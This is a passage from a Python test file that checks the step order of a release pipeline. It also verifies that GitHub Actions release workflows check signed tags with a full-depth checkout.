            "deb-locked",
            "formula",
            "tap",
            "merge",
            "readback",
        ]
    elif flags == ["--build-from-source"]:
        assert seen == [
            "create-draft",
            "linux",
            "deb",
            "publish-immutable",
            "linux-locked",
            "deb-locked",
            "formula",
            "tap",
            "readback",
        ]
    else:
        assert seen == [
            "create-draft",
            "linux",
            "deb",
            "bottle-wait",
            "publish-immutable",
            "linux-locked",
            "deb-locked",
            "sig-check",
            "immutable-check",
        ]


def test_release_workflows_verify_signed_tags_on_tag_push():
    expectations = {
        ".github/workflows/sudo-release.yml": (
            "needs: [packaging, bottle]",
            "needs: [packaging, linux-artifact]",
        ),
        ".github/workflows/sudo-deb.yml": ("needs: [build, installer-media]",),
    }
    for relpath, required_needs in expectations.items():
        path = ROOT / relpath
        if not path.is_file():
            pytest.skip(f"{relpath} was stripped by the CI overlay")
        text = path.read_text(encoding="utf-8")
        assert "verify_ci_signed_tag" in text, relpath
        assert "github.ref_type == 'tag'" in text, relpath
        # `actions/checkout` defaults to fetch-depth: 1, which binds refs/tags/<tag>
        # to the commit instead of the annotated tag object. Require fetch-depth: 0
        # before the tag-verification step in each workflow.
        verify_pos = text.index("verify_ci_signed_tag")
        assert "fetch-depth: 0" in text[:verify_pos], relpath
        for needs in required_needs:
            assert needs in text, (relpath, needs)
